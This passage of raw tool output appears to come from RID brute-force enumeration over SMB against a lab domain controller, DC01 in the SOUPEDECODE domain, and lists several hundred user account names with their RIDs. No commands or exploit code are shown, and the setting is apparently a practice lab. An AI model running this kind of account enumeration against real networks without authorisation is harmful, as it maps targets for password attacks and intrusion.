SMB         10.201.15.38    445    DC01             1311: SOUPEDECODE\ucolin208 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1312: SOUPEDECODE\xpenny209 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1313: SOUPEDECODE\ytara210 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1314: SOUPEDECODE\ubianca211 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1315: SOUPEDECODE\mquinn212 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1316: SOUPEDECODE\arachel213 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1317: SOUPEDECODE\flila214 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1318: SOUPEDECODE\jquinton215 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1319: SOUPEDECODE\gulysses216 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1320: SOUPEDECODE\mpaula217 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1321: SOUPEDECODE\bfelix218 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1322: SOUPEDECODE\lolivia219 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1323: SOUPEDECODE\xdiana220 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1324: SOUPEDECODE\dtracy221 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1325: SOUPEDECODE\hharper222 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1326: SOUPEDECODE\eviolet223 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1327: SOUPEDECODE\npaul224 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1328: SOUPEDECODE\rivy225 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1329: SOUPEDECODE\atom226 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1330: SOUPEDECODE\jrose227 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1331: SOUPEDECODE\dgeorge228 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1332: SOUPEDECODE\egrace229 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1333: SOUPEDECODE\ffiona230 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1334: SOUPEDECODE\gvincent231 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1335: SOUPEDECODE\neric232 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1336: SOUPEDECODE\fpeter233 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1337: SOUPEDECODE\ljack234 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1338: SOUPEDECODE\xursula235 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1339: SOUPEDECODE\ecody236 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1340: SOUPEDECODE\acarl237 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1341: SOUPEDECODE\halice238 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1342: SOUPEDECODE\fgeorge239 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1343: SOUPEDECODE\tnathan240 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1344: SOUPEDECODE\ndelia241 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1345: SOUPEDECODE\bpeter242 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1346: SOUPEDECODE\qalice243 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1347: SOUPEDECODE\ipenny244 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1348: SOUPEDECODE\ygrace245 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1349: SOUPEDECODE\luna246 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1350: SOUPEDECODE\erose248 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1351: SOUPEDECODE\roliver249 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1352: SOUPEDECODE\stom250 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1353: SOUPEDECODE\kalice251 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1354: SOUPEDECODE\syara252 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1355: SOUPEDECODE\wpaula254 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1356: SOUPEDECODE\ypaul255 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1357: SOUPEDECODE\cnathan256 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1358: SOUPEDECODE\uuma257 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1359: SOUPEDECODE\nnoah258 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1360: SOUPEDECODE\yrachel259 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1361: SOUPEDECODE\vjudy260 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1362: SOUPEDECODE\dkate261 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1363: SOUPEDECODE\efelix262 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1364: SOUPEDECODE\qquinn263 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1365: SOUPEDECODE\hbeth264 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1366: SOUPEDECODE\jlaura265 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1367: SOUPEDECODE\cwillow266 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1368: SOUPEDECODE\wkate267 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1369: SOUPEDECODE\sgeorge268 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1370: SOUPEDECODE\nmona269 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1371: SOUPEDECODE\fpeter270 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1372: SOUPEDECODE\jpaul271 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1373: SOUPEDECODE\joliver272 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1374: SOUPEDECODE\opeter273 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1375: SOUPEDECODE\wfaith274 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1376: SOUPEDECODE\dkaren275 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1377: SOUPEDECODE\oulysses276 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1378: SOUPEDECODE\atom277 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1379: SOUPEDECODE\ibianca278 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1380: SOUPEDECODE\fhenry279 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1381: SOUPEDECODE\uulysses280 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1382: SOUPEDECODE\gpaul281 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1383: SOUPEDECODE\lisaac282 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1384: SOUPEDECODE\cuna283 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1385: SOUPEDECODE\fnora284 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1386: SOUPEDECODE\idelia286 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1387: SOUPEDECODE\vrose287 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1388: SOUPEDECODE\qkevin288 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1389: SOUPEDECODE\qjack289 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1390: SOUPEDECODE\qopal290 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1391: SOUPEDECODE\enoah291 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1392: SOUPEDECODE\qsteve292 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1393: SOUPEDECODE\vdelia293 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1394: SOUPEDECODE\wursula294 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1395: SOUPEDECODE\wliam295 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1396: SOUPEDECODE\pkate296 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1397: SOUPEDECODE\txander297 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1398: SOUPEDECODE\vkaren298 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1399: SOUPEDECODE\fsean299 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1400: SOUPEDECODE\mian300 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1401: SOUPEDECODE\sbeth301 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1402: SOUPEDECODE\dmike302 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1403: SOUPEDECODE\aulysses303 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1404: SOUPEDECODE\eolivia304 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1405: SOUPEDECODE\oisaac306 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1406: SOUPEDECODE\niris307 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1407: SOUPEDECODE\doscar308 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1408: SOUPEDECODE\cpeter309 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1409: SOUPEDECODE\onora310 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1410: SOUPEDECODE\sreed311 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1411: SOUPEDECODE\vbob312 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1412: SOUPEDECODE\osean313 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1413: SOUPEDECODE\piris314 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1414: SOUPEDECODE\kaaron315 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1415: SOUPEDECODE\faaron316 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1416: SOUPEDECODE\mpeter317 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1417: SOUPEDECODE\bpenny318 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1418: SOUPEDECODE\fian319 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1419: SOUPEDECODE\atara320 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1420: SOUPEDECODE\vnoah321 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1421: SOUPEDECODE\prachel322 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1422: SOUPEDECODE\oquincy323 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1423: SOUPEDECODE\qoscar324 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1424: SOUPEDECODE\fdelia325 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1425: SOUPEDECODE\kjack326 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1426: SOUPEDECODE\yeli327 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1427: SOUPEDECODE\bzane328 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1428: SOUPEDECODE\cmark329 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1429: SOUPEDECODE\nyara330 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1430: SOUPEDECODE\saiden331 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1431: SOUPEDECODE\nulysses332 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1432: SOUPEDECODE\xwendy333 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1433: SOUPEDECODE\gnora334 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1434: SOUPEDECODE\ejake335 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1435: SOUPEDECODE\hfelix336 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1436: SOUPEDECODE\adelia337 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1437: SOUPEDECODE\ctara338 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1438: SOUPEDECODE\enina339 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1439: SOUPEDECODE\kyusuf340 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1440: SOUPEDECODE\ktara341 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1441: SOUPEDECODE\asophie342 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1442: SOUPEDECODE\bnora343 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1443: SOUPEDECODE\xeva344 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1444: SOUPEDECODE\tharper345 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1445: SOUPEDECODE\mmark346 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1446: SOUPEDECODE\ppenny347 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1447: SOUPEDECODE\bdelia348 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1448: SOUPEDECODE\idaisy349 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1449: SOUPEDECODE\qbob350 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1450: SOUPEDECODE\rpaul351 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1451: SOUPEDECODE\bdavid352 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1452: SOUPEDECODE\ncarl353 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1453: SOUPEDECODE\hyusuf354 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1454: SOUPEDECODE\yadam355 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1455: SOUPEDECODE\evictor356 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1456: SOUPEDECODE\gpenny357 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1457: SOUPEDECODE\taiden358 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1458: SOUPEDECODE\mwyatt359 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1459: SOUPEDECODE\gpeter360 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1460: SOUPEDECODE\xaiden361 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1461: SOUPEDECODE\aopal362 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1462: SOUPEDECODE\bwyatt363 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1463: SOUPEDECODE\ezach364 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1464: SOUPEDECODE\psteve365 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1465: SOUPEDECODE\divy366 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1466: SOUPEDECODE\frachel367 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1467: SOUPEDECODE\eolivia368 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1468: SOUPEDECODE\upaul369 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1469: SOUPEDECODE\duna370 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1470: SOUPEDECODE\ewillow371 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1471: SOUPEDECODE\nkate372 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1472: SOUPEDECODE\cnina373 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1473: SOUPEDECODE\dadam374 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1474: SOUPEDECODE\cvera375 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1475: SOUPEDECODE\irachel376 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1476: SOUPEDECODE\zwyatt377 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1477: SOUPEDECODE\smike378 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1478: SOUPEDECODE\wiris379 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1479: SOUPEDECODE\itara380 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1480: SOUPEDECODE\akylie381 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1481: SOUPEDECODE\hsam382 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1482: SOUPEDECODE\azara383 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1483: SOUPEDECODE\ywyatt384 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1484: SOUPEDECODE\tbob385 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1485: SOUPEDECODE\acarl386 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1486: SOUPEDECODE\jmegan387 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1487: SOUPEDECODE\sjudy388 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1488: SOUPEDECODE\jfrank389 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1489: SOUPEDECODE\rzane390 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1490: SOUPEDECODE\mmegan391 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1491: SOUPEDECODE\hgavin392 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1492: SOUPEDECODE\ftara393 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1493: SOUPEDECODE\qxander394 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1494: SOUPEDECODE\syusuf396 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1495: SOUPEDECODE\ghelen397 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1496: SOUPEDECODE\ztara398 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1497: SOUPEDECODE\kivy399 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1498: SOUPEDECODE\fyvonne400 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1499: SOUPEDECODE\mvera401 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1500: SOUPEDECODE\dquinton402 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1501: SOUPEDECODE\ivincent403 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1502: SOUPEDECODE\lrose404 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1503: SOUPEDECODE\vhannah405 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1504: SOUPEDECODE\wulysses406 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1505: SOUPEDECODE\nisaac407 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1506: SOUPEDECODE\naiden408 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1507: SOUPEDECODE\jtara409 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1508: SOUPEDECODE\hcharlie410 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1509: SOUPEDECODE\ekaren411 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1510: SOUPEDECODE\bbeth412 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1511: SOUPEDECODE\hpenny413 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1512: SOUPEDECODE\jgavin414 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1513: SOUPEDECODE\waiden415 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1514: SOUPEDECODE\ncolin416 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1515: SOUPEDECODE\copal417 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1516: SOUPEDECODE\ieric418 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1517: SOUPEDECODE\pbella419 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1518: SOUPEDECODE\mnina420 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1519: SOUPEDECODE\ftara421 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1520: SOUPEDECODE\itina422 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1521: SOUPEDECODE\cgloria423 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1522: SOUPEDECODE\ovictor424 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1523: SOUPEDECODE\qrachel425 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1524: SOUPEDECODE\mximena426 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1525: SOUPEDECODE\zzach427 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1526: SOUPEDECODE\knora428 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1527: SOUPEDECODE\knora429 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1528: SOUPEDECODE\snoah430 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1529: SOUPEDECODE\iisaac431 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1530: SOUPEDECODE\ezane432 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1531: SOUPEDECODE\ylila433 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1532: SOUPEDECODE\rgavin434 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1533: SOUPEDECODE\qtina435 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1534: SOUPEDECODE\breed436 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1535: SOUPEDECODE\keli437 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1536: SOUPEDECODE\azach438 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1537: SOUPEDECODE\iopal439 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1538: SOUPEDECODE\khelen440 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1539: SOUPEDECODE\osean441 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1540: SOUPEDECODE\gsophie442 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1541: SOUPEDECODE\veric443 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1542: SOUPEDECODE\ngloria444 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1543: SOUPEDECODE\mnora445 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1544: SOUPEDECODE\cdelia446 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1545: SOUPEDECODE\doliver447 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1546: SOUPEDECODE\ffelix448 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1547: SOUPEDECODE\zmark449 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1548: SOUPEDECODE\hadam450 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1549: SOUPEDECODE\qbella451 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1550: SOUPEDECODE\iyvonne452 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1551: SOUPEDECODE\bsophie453 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1552: SOUPEDECODE\jnathan454 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1553: SOUPEDECODE\ngavin455 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1554: SOUPEDECODE\pmark456 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1555: SOUPEDECODE\pzara457 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1556: SOUPEDECODE\nyusuf458 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1557: SOUPEDECODE\evera459 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1558: SOUPEDECODE\wfiona460 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1559: SOUPEDECODE\rharper461 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1560: SOUPEDECODE\muna462 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1561: SOUPEDECODE\oxander463 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1562: SOUPEDECODE\civy464 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1563: SOUPEDECODE\wliam465 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1564: SOUPEDECODE\dfiona466 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1565: SOUPEDECODE\thelen467 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1566: SOUPEDECODE\gnora468 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1567: SOUPEDECODE\brose469 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1568: SOUPEDECODE\pgloria470 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1569: SOUPEDECODE\pvictor471 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1570: SOUPEDECODE\zfiona472 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1571: SOUPEDECODE\jjohn473 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1572: SOUPEDECODE\daaron474 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1573: SOUPEDECODE\oquincy475 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1574: SOUPEDECODE\eeli476 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1575: SOUPEDECODE\vrose477 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1576: SOUPEDECODE\mwillow478 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1577: SOUPEDECODE\akylie479 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1578: SOUPEDECODE\xopal480 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1579: SOUPEDECODE\rvera481 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1580: SOUPEDECODE\lian482 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1581: SOUPEDECODE\gcolin483 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1582: SOUPEDECODE\ycolin484 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1583: SOUPEDECODE\tcharlie485 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1584: SOUPEDECODE\cpenny486 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1585: SOUPEDECODE\zian487 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1586: SOUPEDECODE\gtom488 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1587: SOUPEDECODE\qximena489 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1588: SOUPEDECODE\tgrace490 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1589: SOUPEDECODE\jbella491 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1590: SOUPEDECODE\myusuf492 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1591: SOUPEDECODE\hpeter493 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1592: SOUPEDECODE\nzara494 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1593: SOUPEDECODE\rquinn495 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1594: SOUPEDECODE\tdelia497 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1595: SOUPEDECODE\qkevin498 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1596: SOUPEDECODE\gquinn499 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1597: SOUPEDECODE\ftina500 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1598: SOUPEDECODE\wliam501 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1599: SOUPEDECODE\pfelix502 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1600: SOUPEDECODE\cleo503 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1601: SOUPEDECODE\hmike504 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1602: SOUPEDECODE\arose505 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1603: SOUPEDECODE\jrachel506 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1604: SOUPEDECODE\quma508 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1605: SOUPEDECODE\czach509 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1606: SOUPEDECODE\klila510 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1607: SOUPEDECODE\amona511 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1608: SOUPEDECODE\ffelix512 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1609: SOUPEDECODE\ctracy513 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1610: SOUPEDECODE\exenia514 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1611: SOUPEDECODE\hian515 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1612: SOUPEDECODE\dkylie516 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1613: SOUPEDECODE\orose517 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1614: SOUPEDECODE\oyusuf518 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1615: SOUPEDECODE\feva519 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1616: SOUPEDECODE\ksteve520 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1617: SOUPEDECODE\llila521 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1618: SOUPEDECODE\cviolet522 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1619: SOUPEDECODE\rwyatt523 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1620: SOUPEDECODE\izane524 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1621: SOUPEDECODE\lcody525 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1622: SOUPEDECODE\izara526 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1623: SOUPEDECODE\oulysses527 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1624: SOUPEDECODE\dhenry528 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1625: SOUPEDECODE\pfiona529 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1626: SOUPEDECODE\qleo530 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1627: SOUPEDECODE\ljudy531 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1628: SOUPEDECODE\ltara532 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1629: SOUPEDECODE\bwillow533 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1630: SOUPEDECODE\dyusuf534 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1631: SOUPEDECODE\fethan535 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1632: SOUPEDECODE\lfaith536 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1633: SOUPEDECODE\lfiona538 (SidTypeUser)
